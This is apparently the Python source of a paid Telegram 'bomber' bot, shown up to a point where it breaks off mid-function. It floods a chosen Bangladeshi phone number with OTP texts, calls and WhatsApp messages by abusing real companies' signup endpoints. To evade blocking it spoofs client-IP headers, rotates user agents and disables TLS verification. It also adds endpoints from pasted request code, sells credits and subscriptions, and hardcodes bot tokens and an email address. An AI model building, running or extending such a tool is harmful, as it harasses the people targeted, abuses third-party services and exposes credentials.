import os
import re
import ast
import sys
import random
import string
import sqlite3
import logging
import aiohttp
import asyncio
import ssl
import json
import io
import time
import py_compile
from collections import deque
from datetime import datetime, timezone, timedelta
from telegram import (
    Update, InlineKeyboardButton, InlineKeyboardMarkup,
    ReplyKeyboardMarkup, KeyboardButton, ReplyKeyboardRemove,
    MenuButtonDefault
)
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters
)


def name_design(text: str) -> str:
    """Converts ASCII letters and digits into bold serif style."""
    normal = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
    styled = "𝐀𝐁𝐂𝐃𝐄𝐅𝐆𝐇𝐈𝐉𝐊𝐋𝐌𝐍𝐎𝐏𝐐𝐑𝐒𝐓𝐔𝐕𝐖𝐗𝐘𝐙𝐚𝐛𝐜𝐝𝐞𝐟𝐠𝐡𝐢𝐣𝐤𝐥𝐦𝐧𝐨𝐩𝐪𝐫𝐬𝐭𝐮𝐯𝐰𝐱𝐲𝐳𝟎𝟏𝟐𝟑𝟒𝟓𝟔𝟕𝟖𝟗"
    return (text or "").translate(str.maketrans(normal, styled))


# --- DANGEROUS ROTATING EMOJIS & SINGLE-LINE BAR ---
DANGER_EMOJIS = ["☠️", "⚔️", "🔥", "💥", "🩸", "⚡", "🛸", "💣"]
DANGER_BADGES = ["☠️", "🔥", "⚔️", "💥", "🩸", "⚡"]

DANGER_FRAMES = [
    ("☠️", "⚔️", "🔥", "💥"),
    ("🔥", "💣", "⚡", "🩸"),
    ("⚔️", "🛸", "☠️", "🔥"),
    ("💥", "⚡", "💣", "🩸"),
]


def get_anim_tick(offset: int = 0) -> int:
    return int(time.time()) + offset


def _rotating_emojis(tick: int, count: int = 4) -> list[str]:
    n = len(DANGER_EMOJIS)
    start = tick % n
    return [DANGER_EMOJIS[(start + i) % n] for i in range(count)]


def build_dangerous_header(title: str, tick: int | None = None) -> str:
    t = get_anim_tick() if tick is None else int(tick)
    f1, f2, f3, f4 = DANGER_FRAMES[t % len(DANGER_FRAMES)]
    styled_title = name_design(title)
    return (
        f"{f1} ━━━ ⟪ {f2} **{styled_title}** {f3} ⟫ ━━━ {f4}\n"
        f"{f3} ✦ {name_design('ENGINE BY RAKIBx')} ✦ {f1}"
    )


def _build_single_line_bar(pct: int, tick: int | None = None, width: int = 18) -> str:
    """Always renders on ONE single line using ▰ and ▱."""
    t = get_anim_tick() if tick is None else int(tick)
    clamped = max(0, min(100, int(pct)))
    filled = width if clamped >= 100 else min(width, max(0, int(round((clamped / 100.0) * width))))
    lead = DANGER_EMOJIS[t % len(DANGER_EMOJIS)]
    tail = DANGER_EMOJIS[(t + 2) % len(DANGER_EMOJIS)]
    bar = ("▰" * filled) + ("▱" * (width - filled))
    return f"{lead} {bar} {tail} {clamped}%"


def _build_progress_bar(pct: int, tick: int | None = None) -> str:
    return _build_single_line_bar(pct, tick=tick, width=18)


def danger_startup_animation():
    if not sys.stdout.isatty():
        return
    os.system("cls" if os.name == "nt" else "clear")
    frames = [
        ("☠️", "⚔️", "IGNITING RAKIBx OVERDRIVE"),
        ("🔥", "💥", "SYNCING ALL-IN-ONE ENGINE"),
        ("🩸", "⚡", "LOADING AUTO API ANALYZER"),
        ("🛸", "💣", "SYSTEM ARMED & DANGEROUS"),
    ]
    for idx, (left_i, right_i, stage_txt) in enumerate(frames, 1):
        bar = "▰" * (idx * 5) + "▱" * (20 - idx * 5)
        styled_stage = name_design(stage_txt)
        sys.stdout.write(f"\r{left_i} [{bar}] {idx * 25}% | {styled_stage} {right_i}")
        sys.stdout.flush()
        time.sleep(0.15)
    print(f"\n☠️🔥 {name_design('RAKIBx SYSTEM ARMED')} 🔥☠️")


# --- BY RAKIB CONFIGURATION & SETUP ---
ADMIN_BOT_TOKEN = os.getenv("ADMIN_BOT_TOKEN", "9119895936:AAGd64KFmYVWdS9D4slueveT-moKyYRN1-o")
USER_BOT_TOKEN = os.getenv("USER_BOT_TOKEN", "9203278906:AAG-llRCs-T0RuD4cJhQZHvRuRxFA-kISNc")

OWNER_ADMIN_ID = int(os.getenv("OWNER_ADMIN_ID", "8448890906"))
STALE_TEST_ADMIN_IDS = {72493}

DB_PATH = os.getenv("DB_PATH", "botahad.db")
LOG_FILE = os.getenv("LOG_FILE", "bot_errors.log")

BKASH_NUMBER = "01800000000"
SUPPORT_TG = "@t.me/rakibx7779"
SUPPORT_WA = "01800000000"
SUPPORT_TIKTOK_URL = "https://www.tiktok.com/@hyper_skylara_07?_r=1&_t=ZS-9Be25u6TCPB"

DEFAULT_AUTO_TEST_PHONE = os.getenv("DEFAULT_AUTO_TEST_PHONE", "01618461953")

INITIAL_CREDITS = 5
DAILY_BONUS_CREDITS = 3
DAILY_BONUS_HOURS = 24
REFERRAL_CREDITS = 10
BOMBING_POINT_COST = 1


def get_no_coin_message() -> str:
    return (
        f"{build_dangerous_header('ENERGY DEPLETED')}\n"
        f"🩸 **{name_design('Wallet')}:** `0 {name_design('Coins')}`\n"
        f"💥 {name_design('Tap')} **💥 {name_design('DAILY DROP')}** {name_design('or')} **🛸 {name_design('CONTACT')}**\n"
        f"☠️ **{name_design('Execution locked until coins are added')}**"
    )


CUSTOM_SMS_GATEWAY_URL = os.getenv("CUSTOM_SMS_GATEWAY_URL", "https://custom-sms-api-beta.vercel.app")
FIREBASE_RTDB_BASE_URL = os.getenv("FIREBASE_RTDB_BASE_URL", "https://zenixcustomsms-default-rtdb.firebaseio.com")
FIREBASE_USER_UID = os.getenv("FIREBASE_USER_UID", "usr_b2VqZWp3bm4wQGdt")
FIREBASE_USER_EMAIL = os.getenv("FIREBASE_USER_EMAIL", "oejejwnn0@gmail.com")
SYNC_FIREBASE_ON_CUSTOM_SMS = os.getenv("SYNC_FIREBASE_ON_CUSTOM_SMS", "1").strip() == "1"

RAW_PROXY_LIST = [p.strip() for p in os.getenv("PROXY_LIST", "").split(",") if p.strip()]

CALL_INTERVAL_SEC = 1.0
FAST_SWITCH_THRESHOLD_MS = 650
FAST_REQ_TIMEOUT = 2.0
FAST_CONNECT_TIMEOUT = 1.0
MAX_CONCURRENT_SOCKETS = 800
PER_HOST_LIMIT = 200
UI_EDIT_INTERVAL = 1.0
DB_FLUSH_INTERVAL = 0.6

DEFAULT_WELCOME_MSG = (
    f"☠️ **{name_design('RAKIBx Turbo Core ONLINE')}**\n"
    f"⚔️ **{name_design('Send 11-Digit Number Anytime to Fire')}**\n"
    f"🔥 {name_design('Or select a lethal module below')}"
)

SUBSCRIPTION_PACKAGES = [
    {"id": "pkg_7d", "name": f"⚔️ {name_design('7D OVERLORD')}", "days": 7, "price": "৳50", "bonus_coins": 20},
    {"id": "pkg_15d", "name": f"🔥 {name_design('15D PHANTOM')}", "days": 15, "price": "৳90", "bonus_coins": 50},
    {"id": "pkg_30d", "name": f"☠️ {name_design('30D TITAN')}", "days": 30, "price": "৳150", "bonus_coins": 120},
]

DEFAULT_LABELS = {
    "all_in_one": f"💣 {name_design('ALL IN ONE')}",
    "call": f"📞 {name_design('CALL BLAST')}",
    "sms": f"📩 {name_design('SMS BLAST')}",
    "custom_sms": f"✉️ {name_design('CUSTOM SMS')}",
    "wa": f"💬 {name_design('WA BLAST')}",
    "bonus": f"💥 {name_design('DAILY DROP')}",
    "profile": f"☠️ {name_design('PROFILE')}",
    "buy": f"⚔️ {name_design('VIP VAULT')}",
    "refer": f"🚀 {name_design('REFER WIN')}",
    "redeem": f"🎟️ {name_design('REDEEM')}",
    "support": f"🛸 {name_design('CONTACT')}",
}

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 16; V2427 Build/BP2A.250605.031.A3_V000L1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.8103.50 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 15; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.7900.45 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/155.0.7800.30 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.3 Mobile/15E148 Safari/604.1",
]

ADULT_BLOCK_KEYWORDS = (
    "porn", "xxx", "sex", "nsfw", "nude", "cam", "onlyfans",
    "xvideos", "xnxx", "pornhub", "erotic", "18plus", "18+"
)


def _is_18_plus_endpoint(text: str) -> bool:
    low = (text or "").lower()
    return any(k in low for k in ADULT_BLOCK_KEYWORDS)


class _IdentityIPRotator:
    def __init__(self, proxies: list[str] | None = None):
        self.proxies = list(proxies or [])
        self._proxy_idx = 0
        self._ip_counter = random.randint(1000, 99999)
        self._bad_ips: set[str] = set()

    @staticmethod
    def _gen_public_ipv4() -> str:
        while True:
            a = random.choice([103, 114, 118, 157, 172, 185, 192, 202, 203, 45, 91, 104])
            b = random.randint(1, 254)
            c = random.randint(1, 254)
            d = random.randint(2, 254)
            if a == 10 or (a == 172 and 16 <= b <= 31) or (a == 192 and b == 168):
                continue
            return f"{a}.{b}.{c}.{d}"

    def next_ip(self, force_switch: bool = False) -> str:
        self._ip_counter += 1
        for _ in range(10):
            candidate = self._gen_public_ipv4()
            if candidate not in self._bad_ips or force_switch:
                return candidate
        self._bad_ips.clear()
        return self._gen_public_ipv4()

    def mark_ip_slow_or_blocked(self, ip_addr: str):
        if ip_addr:
            self._bad_ips.add(ip_addr)
            if len(self._bad_ips) > 250:
                self._bad_ips.clear()

    def next_proxy(self, force_switch: bool = False) -> str | None:
        if not self.proxies:
            return None
        if force_switch or len(self.proxies) > 1:
            self._proxy_idx = (self._proxy_idx + 1) % len(self.proxies)
        return self.proxies[self._proxy_idx]

    def build_rotated_headers(self, base_headers: dict | None = None, force_switch: bool = False) -> tuple[dict, str]:
        ip1 = self.next_ip(force_switch=force_switch)
        ip2 = self.next_ip(force_switch=True)
        ua = random.choice(USER_AGENTS)
        out = {}
        for k, v in (base_headers or {}).items():
            if k.lower() == "accept-encoding":
                out[k] = "gzip, deflate"
            else:
                out[k] = v
        out.setdefault("Accept-Encoding", "gzip, deflate")
        out["User-Agent"] = ua
        out["X-Forwarded-For"] = f"{ip1}, {ip2}"
        out["X-Real-IP"] = ip1
        out["X-Client-IP"] = ip1
        out["CF-Connecting-IP"] = ip1
        out["True-Client-IP"] = ip1
        out["X-Originating-IP"] = ip1
        out["Forwarded"] = f"for={ip1};proto=https"
        out["X-Request-ID"] = f"rkx-{self._ip_counter}-{random.randint(1000, 9999)}"
        return out, ip1


IP_ROTATOR = _IdentityIPRotator(RAW_PROXY_LIST)


class _NoPollingFilter(logging.Filter):
    def filter(self, record: logging.LogRecord) -> bool:
        msg = record.getMessage()
        noise = ("/getUpdates", "/answerCallbackQuery", "api.telegram.org/bot")
        return not any(n in msg for n in noise)


logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    handlers=[
        logging.FileHandler(LOG_FILE, encoding="utf-8"),
        logging.StreamHandler()
    ]
)
for _h in logging.getLogger().handlers:
    _h.addFilter(_NoPollingFilter())

for _noisy_logger in ("httpx", "telegram.ext", "telegram.bot", "telegram.request"):
    logging.getLogger(_noisy_logger).setLevel(logging.ERROR)

log = logging.getLogger("rakib_bot")

ACTIVE_TASKS = set()
CANCEL_REQUESTS = set()
BACKGROUND_TASKS: dict[int, asyncio.Task] = {}
BACKGROUND_JOB_META: dict[int, dict] = {}
TOTAL_API_FAILURES = 0
TOTAL_IP_SWITCHES = 0
GLOBAL_USER_APPLICATION = None
GLOBAL_ADMIN_APPLICATION = None
BOT_SHUTDOWN_EVENT: asyncio.Event | None = None

LIVE_STREAM_EVENTS = deque(maxlen=24)
RECENT_RUNTIME_LOGS = deque(maxlen=60)
ACTIVE_LIVE_WATCHERS: dict[int, int] = {}
ACTIVE_ADMIN_LIVE_CARDS: dict[tuple[int, int], str] = {}
_LIVE_WATCH_LOCK = asyncio.Lock()
_LAST_WATCH_PUSH = 0.0

_DB_LOG_BUFFER: dict[tuple[int, str, str], list[int]] = {}
_DB_LOG_LOCK = asyncio.Lock()
_LAST_DB_FLUSH = 0.0

_ssl = ssl.create_default_context()
_ssl.check_hostname = False
_ssl.verify_mode = ssl.CERT_NONE


def record_runtime_log(level: str, msg: str):
    if any(x in msg for x in ("/getUpdates", "/answerCallbackQuery", "api.telegram.org/bot")):
        return
    ts = datetime.now().strftime("%H:%M:%S")
    entry = f"[{ts}] [{level}] {msg}"
    RECENT_RUNTIME_LOGS.append(entry)
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(entry + "\n")
    except Exception:
        pass


def _format_phone_number(phone: str) -> dict:
    cleaned = ''.join(filter(str.isdigit, phone))
    if cleaned.startswith('880'):
        cleaned = cleaned[3:]
    elif cleaned.startswith('88'):
        cleaned = cleaned[2:]
    elif cleaned.startswith('0'):
        cleaned = cleaned[1:]
    if not cleaned.startswith('1') or len(cleaned) < 10:
        cleaned = cleaned.zfill(10)
    return {
        'original': phone,
        'cleaned': cleaned,
        'with_0': f"0{cleaned}",
        'with_88': f"88{cleaned}",
        'with_plus88': f"+88{cleaned}",
        'with_880': f"880{cleaned}",
        'with_plus880': f"+880{cleaned}"
    }


def is_valid_11_digit_bd(phone: str) -> bool:
    digits = ''.join(filter(str.isdigit, phone))
    return len(digits) == 11 and digits.startswith("01")


async def _read_response_safe(resp: aiohttp.ClientResponse) -> str:
    try:
        txt = await resp.text()
        return re.sub(r"\s+", " ", txt).strip()[:160] or "(empty)"
    except Exception:
        try:
            raw_bytes = await resp.read()
            decoded = raw_bytes.decode("utf-8", errors="ignore")
            cleaned = re.sub(r"[^\x20-\x7E]+", " ", decoded).strip()[:140]
            return cleaned or f"raw_bytes({len(raw_bytes)}B)"
        except Exception as ex:
            return f"read_err({str(ex)[:60]})"


PHONE_FIELD_KEYS = (
    "phone", "phonenumber", "phone_number", "mobile", "mobilenumber",
    "mobile_number", "msisdn", "number", "contact", "username",
    "num", "recipient", "to", "receiver", "target", "user", "login"
)

MSG_FIELD_KEYS = (
    "input", "message", "msg", "text", "body", "content", "sms", "otp_text"
)


def _auto_heal_and_place_phone(s: str, fixes: list[str] | None = None) -> str:
    if not isinstance(s, str):
        return s
    out = s.strip()

    if re.search(r'\n{3,}', out):
        out = re.sub(r'\n{3,}', '\n\n', out)
        if fixes is not None:
            fixes.append("Cleaned extra blank lines")

    if re.search(r'[ \t]{2,}', out):
        out = re.sub(r'(?m)^([ \t]*)\S.*', lambda m: m.group(1) + re.sub(r'[ \t]{2,}', ' ', m.group(0)[len(m.group(1)):]), out)
        if fixes is not None:
            fixes.append("Fixed extra spaces")

    if re.search(r'(?m)^\s*Import\s+', out):
        out = re.sub(r'(?m)^\s*Import\s+', 'import ', out)
        if fixes is not None:
            fixes.append("Fixed `Import` -> `import`")

    if '\\"' in out:
        out = out.replace('\\"', '"')
        if fixes is not None:
            fixes.append("Normalized `\\"` -> `\"`")

    variant_ph_map = [
        (r'\{\s*\+880\s*\}|\{\s*phone_?plus_?880\s*\}', "{phone_plus880}"),
        (r'\{\s*880\s*\}|\{\s*phone_?880\s*\}', "{phone_880}"),
        (r'\{\s*\+88\s*\}|\{\s*phone_?plus_?88\s*\}', "{phone_plus88}"),
        (r'\{\s*88\s*\}|\{\s*phone_?88\s*\}', "{phone_88}"),
        (r'\{\s*01\s*\}|\{\s*phone_?0\s*\}|\{\{\s*phone\s*\}\}|<phone>|\[phone\]|\{number\}|\{mobile\}', "{phone_0}"),
        (r'\{\{\s*(?:input|message|msg|text)\s*\}\}|<(?:input|message|msg|text)>|\[(?:input|message|msg|text)\]', "{input}"),
    ]
    for pat, repl in variant_ph_map:
        if re.search(pat, out, flags=re.IGNORECASE):
            out = re.sub(pat, repl, out, flags=re.IGNORECASE)
            if fixes is not None:
                fixes.append(f"Normalized placeholder -> `{repl}`")

    bd_patterns = [
        (r'\+8801[3-9]\d{8}', "{phone_plus880}", "Detected `+8801XXXXXXXXX` -> `{phone_plus880}`"),
        (r'(?<!\d)8801[3-9]\d{8}(?!\d)', "{phone_880}", "Detected `8801XXXXXXXXX` -> `{phone_880}`"),
        (r'\+881[3-9]\d{8}', "{phone_plus88}", "Detected `+881XXXXXXXXX` -> `{phone_plus88}`"),
        (r'(?<!\d)881[3-9]\d{8}(?!\d)', "{phone_88}", "Detected `881XXXXXXXXX` -> `{phone_88}`"),
        (r'(?<!\d)01[3-9]\d{8}(?!\d)', "{phone_0}", "Detected `01XXXXXXXXX` -> `{phone_0}`"),
        (r'(?<![0-9])1[3-9]\d{8}(?![0-9])', "{phone}", "Detected `1XXXXXXXXX` (10-digit) -> `{phone}`"),
    ]
    for pat, repl, desc in bd_patterns:
        if re.search(pat, out):
            out = re.sub(pat, repl, out)
            if fixes is not None:
                fixes.append(desc)

    return out


def _self_heal_script_file():
    path = os.path.abspath(__file__)
    try:
        with open(path, "r", encoding="utf-8") as f:
            src = f.read()
        cleaned = re.sub(r'[ \t]+(?=\r?\n)', '', src)
        cleaned = re.sub(r'\n{4,}', '\n\n\n', cleaned)
        if cleaned != src:
            with open(path, "w", encoding="utf-8") as f:
                f.write(cleaned)
        py_compile.compile(path, doraise=True)
    except Exception:
        pass


def _inject_phone_placeholders(obj, phone_data: dict, custom_msg: str = ""):
    effective_msg = custom_msg.strip() if custom_msg and custom_msg.strip() else "Hello"
    with_plus88 = phone_data.get("with_plus88") or f"+{phone_data['with_88']}"

    def _replace_str(s: str) -> str:
        out = s
        replacements = {
            "{phone_plus880}": phone_data["with_plus880"],
            "{phone_880}": phone_data["with_880"],
            "{phone_plus88}": with_plus88,
            "{phone_88}": phone_data["with_88"],
            "{phone_0}": phone_data["with_0"],
            "{phone}": phone_data["cleaned"],
            "{input}": effective_msg,
            "{message}": effective_msg,
            "{msg}": effective_msg,
            "{text}": effective_msg,
        }
        for k, v in replacements.items():
            if k in out:
                out = out.replace(k, v)
        out = re.sub(r'\+8801[3-9]\d{8}', phone_data["with_plus880"], out)
        out = re.sub(r'(?<!\d)8801[3-9]\d{8}(?!\d)', phone_data["with_880"], out)
        out = re.sub(r'\+881[3-9]\d{8}', with_plus88, out)
        out = re.sub(r'(?<!\d)881[3-9]\d{8}(?!\d)', phone_data["with_88"], out)
        out = re.sub(r'(?<!\d)01[3-9]\d{8}(?!\d)', phone_data["with_0"], out)
        return out

    if isinstance(obj, dict):
        return {k: _inject_phone_placeholders(v, phone_data, effective_msg) for k, v in obj.items()}
    elif isinstance(obj, list):
        return [_inject_phone_placeholders(x, phone_data, effective_msg) for x in obj]
    elif isinstance(obj, str):
        return _replace_str(obj)
    return obj


def _extract_brace_block(text: str, start_idx: int) -> tuple[str, int]:
    brace_pos = text.find("{", start_idx)
    if brace_pos == -1:
        return "", -1
    depth = 0
    in_str = None
    escape = False
    for i in range(brace_pos, len(text)):
        ch = text[i]
        if escape:
            escape = False
            continue
        if ch == "\\":
            escape = True
            continue
        if in_str:
            if ch == in_str:
                in_str = None
            continue
        if ch in ('"', "'"):
            in_str = ch
            continue
        if ch == "{":
            depth += 1
        elif ch == "}":
            depth -= 1
            if depth == 0:
                return text[brace_pos:i + 1], i + 1
    return text[brace_pos:], len(text)


def _safe_parse_dict_or_str(raw_val: str):
    cleaned = raw_val.strip()
    cleaned = cleaned.replace('\\"', '"').replace("\\'", "'")
    cleaned = re.sub(r'""([^"]*)""', r'"\1"', cleaned)
    py_val = re.sub(
        r'\bnull\b', 'None',
        re.sub(r'\btrue\b', 'True', re.sub(r'\bfalse\b', 'False', cleaned))
    )
    try:
        return ast.literal_eval(py_val)
    except Exception:
        try:
            return json.loads(cleaned)
        except Exception:
            pairs = re.findall(r'["']([^"']+)["']\s*:\s*["']([^"']*)["']', cleaned)
            if pairs:
                return {k: v for k, v in pairs}
            return cleaned


_CSMS_HEADERS = {
    "User-Agent": USER_AGENTS[0],
    "Accept": "application/json, text/plain, */*",
    "Accept-Encoding": "gzip, deflate",
    "origin": "https://zenix01.vercel.app",
    "x-requested-with": "mark.via.gp",
    "referer": "https://zenix01.vercel.app/"
}

BUILTIN_CUSTOM_SMS_APIS = [
    {
        "name": "Zenix_NumInput_GET",
        "method": "GET",
        "url": CUSTOM_SMS_GATEWAY_URL,
        "params_template": {"num": "{phone_0}", "input": "{input}"},
        "headers": _CSMS_HEADERS
    },
    {
        "name": "Zenix_PhoneMsg_GET",
        "method": "GET",
        "url": CUSTOM_SMS_GATEWAY_URL,
        "params_template": {"phone": "{phone_0}", "message": "{input}"},
        "headers": _CSMS_HEADERS
    },
    {
        "name": "Zenix_ApiSend_POST",
        "method": "POST",
        "url": f"{CUSTOM_SMS_GATEWAY_URL.rstrip('/')}/api/send",
        "headers": {**_CSMS_HEADERS, "Content-Type": "application/json"},
        "json_body": {"num": "{phone_0}", "phone": "{phone_0}", "input": "{input}", "message": "{input}"}
    },
]

BUILTIN_SMS_APIS = [
    {
        "name": "FocusOnlineBD",
        "method": "POST",
        "url": "https://focusonlinebd.com/api/send-reg-otp",
        "headers": {"User-Agent": USER_AGENTS[0], "Content-Type": "application/json", "Accept-Encoding": "gzip, deflate"},
        "json_body": {"phone_number": "{phone_0}"},
    },
    {
        "name": "AmarBay",
        "method": "POST",
        "url": "https://backend.amarbay.com/user/find_user_by_phone/",
        "headers": {"User-Agent": USER_AGENTS[0], "Content-Type": "application/json", "Accept-Encoding": "gzip, deflate"},
        "json_body": {"phone_number": "{phone_0}"},
    },
    {
        "name": "ShadhinMusic",
        "method": "POST",
        "url": "https://connect.shadhinmusic.com/v1/api/otp/send",
        "headers": {"User-Agent": USER_AGENTS[0], "Content-Type": "application/json", "Accept-Encoding": "gzip, deflate"},
        "json_body": {"msisdn": "{phone_88}", "serviceName": "Shadhin Music", "source": "web"},
    },
]

BUILTIN_WA_APIS = [
    {
        "name": "WA_Gateway_Ping",
        "method": "POST",
        "url": "https://api.whatsapp.com/send",
        "headers": {"User-Agent": USER_AGENTS[0], "Content-Type": "application/json", "Accept-Encoding": "gzip, deflate"},
        "json_body": {"phone": "{phone_880}", "message": "{input}"}
    }
]

BUILTIN_CALL_URLS = [
    "http://kamrul24.site/roct_main.php?phone={phone_0}&nid=5845888855",
    "https://cobraexpire.freedev.app/roct_main.php?phone={phone_0}",
    "https://sh-mh.site.je/call.bomb2.php?phone={phone_0}",
    "http://api.sojibbai.com/api.php?phone={phone_0}",
]


def _split_pasted_snippets(code_text: str) -> list[str]:
    text = (code_text or "").strip()
    if not text:
        return []
    text = re.sub(r'(?m)^\s*Import\s+', 'import ', text)
    starts = [
        m.start()
        for m in re.finditer(r'(?m)^(?:import\s+requests\b|url\s*=|https?://[^\s"']+)', text)
    ]
    if len(starts) <= 1:
        return [text]
    chunks = []
    for idx, s_pos in enumerate(starts):
        e_pos = starts[idx + 1] if idx + 1 < len(starts) else len(text)
        part = text[s_pos:e_pos].strip()
        if part:
            chunks.append(part)
    return chunks or [text]


def _detect_preferred_phone_token(key_name: str, existing_val: str = "") -> str:
    ev = str(existing_val or "").strip()
    if "{phone_plus880}" in ev or ev.startswith("+880"):
        return "{phone_plus880}"
    if "{phone_880}" in ev or (ev.startswith("880") and len(ev) >= 12):
        return "{phone_880}"
    if "{phone_plus88}" in ev or ev.startswith("+88"):
        return "{phone_plus88}"
    if "{phone_88}" in ev or (ev.startswith("881") and len(ev) >= 11):
        return "{phone_88}"
    if "{phone}" in ev or (ev.startswith("1") and len(ev) == 10 and ev.isdigit()):
        return "{phone}"
    kl = (key_name or "").lower()
    if "msisdn" in kl or "intl" in kl or "country" in kl:
        return "{phone_880}"
    return "{phone_0}"


def _parse_single_snippet(text: str, default_prefix: str = "Custom", fixes: list[str] | None = None) -> dict | None:
    text = _auto_heal_and_place_phone(text, fixes=fixes)
    if not text:
        return None

    if re.fullmatch(r'https?://[^\s"']+', text):
        url = text
        if "{phone" not in url:
            sep = "&" if "?" in url else "?"
            url = f"{url}{sep}phone={{phone_0}}"
        domain_m = re.search(r'https?://([^/]+)', url)
        return {
            "name": domain_m.group(1) if domain_m else f"{default_prefix}_URL",
            "method": "GET",
            "url": url,
            "headers": {"User-Agent": USER_AGENTS[0], "Accept-Encoding": "gzip, deflate"},
            "json_body": None,
            "raw_body": None,
        }

    url_match = re.search(r'\burl\s*=\s*["']([^"']+)["']', text) or re.search(r'(https?://[^\s"']+)', text)
    if not url_match:
        return None
    url = url_match.group(1).strip()

    method = None
    m_call = re.search(r'requests\.(get|post|put|patch|delete|options)\s*\(', text, re.IGNORECASE)
    if m_call:
        method = m_call.group(1).upper()

    headers = {"User-Agent": USER_AGENTS[0], "Accept-Encoding": "gzip, deflate"}
    h_assign = re.search(r'\bheaders\s*=\s*', text)
    if h_assign:
        block_str, _ = _extract_brace_block(text, h_assign.end())
        if block_str:
            parsed_h = _safe_parse_dict_or_str(block_str)
            if isinstance(parsed_h, dict):
                headers = {str(k): str(v) for k, v in parsed_h.items()}

    params_dict = None
    p_assign = re.search(r'\bparams\s*=\s*', text)
    if p_assign:
        p_block, _ = _extract_brace_block(text, p_assign.end())
        if p_block:
            parsed_p = _safe_parse_dict_or_str(p_block)
            if isinstance(parsed_p, dict) and parsed_p:
                params_dict = {str(k): str(v) for k, v in parsed_p.items()}

    json_body = None
    raw_body = None
    body_assign = re.search(r'\b(?:json_body|payload|data|body)\s*=\s*', text)
    if body_assign:
        after_eq = text[body_assign.end():].lstrip()
        if after_eq.startswith("{"):
            b_block, _ = _extract_brace_block(text, body_assign.end())
            parsed_b = _safe_parse_dict_or_str(b_block)
            if isinstance(parsed_b, dict):
                json_body = parsed_b
            else:
                raw_body = str(parsed_b)

    if not method:
        method = "POST" if (json_body is not None or raw_body is not None) else "GET"

    if isinstance(json_body, dict):
        for k, v in list(json_body.items()):
            kl = k.lower()
            if any(t == kl or t in kl for t in PHONE_FIELD_KEYS) and "{phone" not in str(v):
                json_body[k] = _detect_preferred_phone_token(k, str(v))
            elif any(t == kl or t in kl for t in MSG_FIELD_KEYS) and "{input}" not in str(v):
                json_body[k] = "{input}"

    combined_dump = url + json.dumps(params_dict or {}) + json.dumps(json_body or {}) + str(raw_body or "")
    if "{phone" not in combined_dump:
        if isinstance(json_body, dict):
            json_body["phone"] = "{phone_0}"
        elif isinstance(params_dict, dict):
            params_dict["phone"] = "{phone_0}"
        else:
            sep = "&" if "?" in url else "?"
            url = f"{url}{sep}phone={{phone_0}}"

    domain_m = re.search(r'https?://([^/]+)', url)
    spec = {
        "name": domain_m.group(1) if domain_m else f"{default_prefix}_API",
        "method": method,
        "url": url,
        "headers": headers,
        "json_body": json_body,
        "raw_body": raw_body,
    }
    if params_dict:
        spec["params_template"] = params_dict
    return spec


def parse_python_request_code_to_api_specs(code_text: str, default_prefix: str = "Custom", fixes: list[str] | None = None) -> list[dict]:
    out = []
    for chunk in _split_pasted_snippets(code_text):
        sp = _parse_single_snippet(chunk, default_prefix=default_prefix, fixes=fixes)
        if sp:
            out.append(sp)
    return out


def _build_placed_python_code(specs: list[dict]) -> str:
    blocks = []
    for s in specs:
        lines = ["import requests", f'url = "{s["url"]}"']
        if s.get("params_template"):
            lines.append(f"params = {json.dumps(s['params_template'], indent=2, ensure_ascii=False)}")
        p_arg = ", params=params" if s.get("params_template") else ""
        if s.get("json_body") is not None:
            lines.append(f"payload = {json.dumps(s['json_body'], indent=2, ensure_ascii=False)}")
            lines.append(f"response = requests.{s['method'].lower()}(url{p_arg}, json=payload, headers=headers)")
        else:
            lines.append(f"response = requests.{s['method'].lower()}(url{p_arg}, headers=headers)")
        blocks.append("\n".join(lines))
    return "\n\n".join(blocks)


def validate_api_code_strict(raw_code: str, default_prefix: str = "Custom") -> tuple[bool, str, str, list[dict], list[str]]:
    fixes: list[str] = []
    code = _auto_heal_and_place_phone(raw_code or "", fixes=fixes)
    if not code:
        return False, "Empty code provided.", "", [], fixes
    if _is_18_plus_endpoint(code):
        return False, "18+ endpoint blocked.", "", [], fixes
    if not ("http://" in code or "https://" in code):
        return False, "No valid URL found.", "", [], fixes
    specs = parse_python_request_code_to_api_specs(code, default_prefix=default_prefix, fixes=fixes)
    specs = [sp for sp in specs if not _is_18_plus_endpoint(json.dumps(sp))]
    if not specs:
        return False, "Could not parse request.", "", [], fixes
    return True, "OK", _build_placed_python_code(specs), specs, fixes


async def _test_single_api_spec_live(spec: dict, phone: str, custom_msg: str = "Test OTP") -> dict:
    p_data = _format_phone_number(phone)
    url = _inject_phone_placeholders(spec.get("url") or "", p_data, custom_msg)
    method = (spec.get("method") or "GET").upper()
    headers = _inject_phone_placeholders(spec.get("headers") or {}, p_data, custom_msg)
    rot_h, active_ip = IP_ROTATOR.build_rotated_headers(headers, force_switch=True)
    params_obj = _inject_phone_placeholders(spec["params_template"], p_data, custom_msg) if spec.get("params_template") else None
    body_obj = _inject_phone_placeholders(spec["json_body"], p_data, custom_msg) if spec.get("json_body") is not None else None

    t0 = time.perf_counter()
    timeout = aiohttp.ClientTimeout(total=5.0, connect=2.5)
    async with aiohttp.ClientSession(auto_decompress=False, timeout=timeout, connector=aiohttp.TCPConnector(ssl=_ssl)) as session:
        try:
            kwargs = {"headers": rot_h, "ssl": _ssl}
            if params_obj is not None:
                kwargs["params"] = params_obj
            if body_obj is not None and method not in ("GET", "OPTIONS"):
                kwargs["json"] = body_obj
            async with session.request(method, url, **kwargs) as resp:
                ms = max(1, int((time.perf_counter() - t0) * 1000))
                snippet = await _read_response_safe(resp)
                return {"ok": True, "status": resp.status, "ms": ms, "ip": active_ip, "url": url, "body": snippet}
        except Exception as e:
            ms = max(1, int((time.perf_counter() - t0) * 1000))
